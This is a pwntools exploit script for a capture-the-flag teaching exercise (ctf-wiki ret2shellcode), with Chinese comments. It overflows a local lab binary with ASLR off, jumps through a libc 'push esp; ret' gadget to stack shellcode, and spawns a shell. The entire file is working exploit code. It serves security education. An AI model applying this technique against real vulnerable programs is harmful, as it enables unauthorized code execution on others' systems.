#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验2A-2 ret2shellcode（ctf-wiki example）—— 现代内核可用版
思路：程序无 system("/bin/sh")。ELF 的 PT_GNU_STACK 为 RWE，栈可执行。
     经典解法是把 shellcode 经 strncpy 部署到 .bss 的 buf2(0x804a080)
     再跳过去；但在 5.8+ 内核上，显式 RWE 的 GNU_STACK 不再触发
     READ_IMPLIES_EXEC，.bss 实际为 rw-（gdb info proc mappings 可证），
     跳 buf2 会段错误（见 exp_buf2_classic.py 与报告分析）。
     因此改为：shellcode 直接放在栈上（返回地址之后），
     返回地址覆盖为 libc 中的 push esp; ret（54 c3），
     ret 后 esp 恰好指向 shellcode，push esp; ret 即跳入执行。
     关闭 ASLR 后 libc 基址固定，运行时从 /proc/<pid>/maps 读取。
"""
from pwn import *

context(arch='i386', os='linux', log_level='info')

BIN = './ret2shellcode'
io = process(BIN, aslr=False)          # 关 ASLR，libc 基址可预测

offset = 112                            # gdb 实测 ebp - buf + 4 = 112
libc = ELF('/lib32/libc.so.6')
push_esp_ret_off = 0x22095              # libc 可执行段内的 54 c3 (push esp; ret)
assert libc.read(push_esp_ret_off, 2) == b'\x54\xc3'
libc_base = [b for p, b in io.libs().items() if 'libc.so.6' in p][0]
push_esp_ret = libc_base + push_esp_ret_off
log.info(f'libc base = {hex(libc_base)}, push esp; ret = {hex(push_esp_ret)}')

shellcode = asm(shellcraft.sh())        # execve("/bin/sh",0,0)
log.info(f'shellcode length = {len(shellcode)}')

io.recvuntil(b'!!!\n')
# ret 之后 esp 指向返回地址槽的下一格：NOP 雪橇 + shellcode
payload = b'A' * offset + p32(push_esp_ret) + b'\x90' * 16 + shellcode
io.sendline(payload)

io.sendline(b'echo RET2SHELLCODE_PWNED; id')
_out = io.recvuntil(b'groups', timeout=5)
try:
    _out += io.recv(timeout=0.5)
except Exception:
    pass
import sys as _s; _s.stdout.write(_out.decode('utf-8','replace')); _s.stdout.flush()
log.success('ret2shellcode: shell obtained!')
io.sendline(b'exit')
io.wait()